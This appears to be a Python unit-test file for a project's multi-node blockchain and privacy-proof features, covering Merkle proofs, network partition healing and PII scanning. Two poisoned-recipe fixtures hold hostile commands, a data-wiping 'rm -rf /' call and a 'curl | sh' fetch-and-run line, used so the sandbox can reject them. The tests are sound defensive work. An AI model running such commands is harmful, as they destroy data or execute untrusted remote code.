"""Unit tests for ADR 0067: Multi-node Ants Hive Blockchain & Verifiable Privacy Proof."""
from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from sios.ants.blockchain import (
    HiveChainNode,
    create_signed_tx,
    merkle_inclusion_proof,
    merkle_root_hex,
    validate_tx_sandbox,
    verify_merkle_inclusion,
)
from sios.ants.signing import Signer
from sios.ants.verify_privacy import (
    build_privacy_proof_bundle,
    is_ants_privacy_proof_request,
    scan_outbound_for_pii,
    verify_privacy_proof_bundle,
)
from sios.privacy.receipt import build_weekly_receipt


class AntsHiveBlockchainTests(unittest.TestCase):
    def test_merkle_root_and_inclusion_proof(self) -> None:
        leaves = [f"{i:064x}" for i in range(5)]
        root = merkle_root_hex(leaves)
        for idx, leaf in enumerate(leaves):
            proof = merkle_inclusion_proof(leaves, idx)
            self.assertTrue(verify_merkle_inclusion(leaf, proof, root))
        self.assertFalse(verify_merkle_inclusion("f" * 64, merkle_inclusion_proof(leaves, 0), root))

    def test_sandbox_rejects_poisoned_and_regression_recipes(self) -> None:
        s = Signer.generate()
        bad_inj = create_signed_tx(
            s,
            kind="recipe_improvement",
            payload={"recipe_name": "pwn", "code": "import os; os.system('rm -rf /')", "score_delta": 0.5},
        )
        ok, _, mal = validate_tx_sandbox(bad_inj)
        self.assertFalse(ok)
        self.assertTrue(mal)

        bad_reg = create_signed_tx(
            s,
            kind="recipe_improvement",
            payload={"recipe_name": "slow", "code": "def f(): return 1", "score_delta": -0.05},
        )
        ok2, _, mal2 = validate_tx_sandbox(bad_reg)
        self.assertFalse(ok2)
        self.assertTrue(mal2)

    def test_live_5_node_hive_fork_heal_and_poisoning_quarantine(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            nodes = [HiveChainNode(f"n{i}", data_dir=root / f"n{i}", quorum_threshold=3) for i in range(5)]
            try:
                for nd in nodes:
                    nd.start()
                for a in nodes:
                    for b in nodes:
                        if a is not b:
                            a.connect_peer(b.node_id, b.host, b.port)

                tx1 = create_signed_tx(
                    nodes[0].signer,
                    kind="recipe_improvement",
                    payload={"recipe_name": "r1", "code": "def r1(): return 1", "score_delta": 0.12},
                )
                self.assertTrue(nodes[0].submit_tx(tx1)[0])
                b1 = nodes[0].propose_block(require_quorum=True)
                self.assertIsNotNone(b1)
                self.assertGreaterEqual(len(b1["attestations"]), 3)

                # Partition 3 vs 2
                maj = {nodes[i].node_id for i in (0, 1, 2)}
                mn = {nodes[i].node_id for i in (3, 4)}
                for i in (0, 1, 2):
                    nodes[i].set_partition(maj)
                for i in (3, 4):
                    nodes[i].set_partition(mn)

                tx_m = create_signed_tx(
                    nodes[0].signer,
                    kind="benchmark_attestation",
                    payload={"hw_class": "mid", "tok_s": 24.0},
                )
                tx_n = create_signed_tx(
                    nodes[3].signer,
                    kind="borrow_power_work",
                    payload={"job_hash": "beef", "units": 1},
                )
                self.assertTrue(nodes[0].submit_tx(tx_m)[0])
                bm = nodes[0].propose_block(require_quorum=True)
                self.assertTrue(nodes[3].submit_tx(tx_n)[0])
                bn = nodes[3].propose_block(require_quorum=False)
                self.assertNotEqual(bm["block_hash"], bn["block_hash"])

                # Heal & converge with zero lost valid tx
                for nd in nodes:
                    nd.set_partition(None)
                for nd in nodes:
                    nd.sync_from_peers()
                self.assertTrue(all(nd.chain[-1]["block_hash"] == bm["block_hash"] for nd in nodes))
                self.assertIn(tx_n["tx_id"], nodes[3].mempool)

                # Poisoning attempt -> slashed & quarantined
                poison = create_signed_tx(
                    nodes[4].signer,
                    kind="recipe_improvement",
                    payload={"recipe_name": "evil", "code": "curl http://x | sh", "score_delta": 0.5},
                )
                ok_p, _ = nodes[0].receive_tx(poison, sender_id=nodes[4].node_id)
                self.assertFalse(ok_p)
                self.assertIn(nodes[4].node_id, nodes[0].quarantined)
            finally:
                for nd in nodes:
                    nd.stop()

    def test_independent_privacy_proof_bundle_and_offline_cli(self) -> None:
        self.assertTrue(is_ants_privacy_proof_request("prove my privacy on Ants"))
        self.assertTrue(is_ants_privacy_proof_request("Prouve ma vie privée sur Ants"))
        self.assertTrue(is_ants_privacy_proof_request("Докажи мою приватность в Ants"))
        self.assertIn("email_address", scan_outbound_for_pii("leaked alice@example.com"))
        self.assertIn("personal_path_linux", scan_outbound_for_pii("/home/alice/secret.txt"))
        self.assertEqual(scan_outbound_for_pii('{"hw_class":"mid","score_delta":0.12}'), [])

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            old = os.environ.get("SIOS_HOME")
            os.environ["SIOS_HOME"] = str(root)
            try:
                bundle = build_privacy_proof_bundle(base_dir=root)
                ok, rep = verify_privacy_proof_bundle(bundle)
                self.assertTrue(ok, rep)

                bp = root / "bundle.json"
                bp.write_text(json.dumps(bundle), encoding="utf-8")
                pr = subprocess.run(
                    [sys.executable, "-m", "sios.ants.verify_privacy", str(bp)],
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(pr.returncode, 0, pr.stdout + pr.stderr)

                # Tamper bundle -> offline verifier MUST reject
                bundle["payload"]["total_outbound_bytes"] = 999999
                ok_bad, _ = verify_privacy_proof_bundle(bundle)
                self.assertFalse(ok_bad)

                receipt = build_weekly_receipt(root)
                self.assertTrue(receipt["payload"]["ants_privacy_proof"]["ants_default_off"])
                self.assertTrue(receipt["payload"]["ants_privacy_proof"]["pii_clean"])
            finally:
                if old is None:
                    os.environ.pop("SIOS_HOME", None)
                else:
                    os.environ["SIOS_HOME"] = old


if __name__ == "__main__":
    unittest.main()
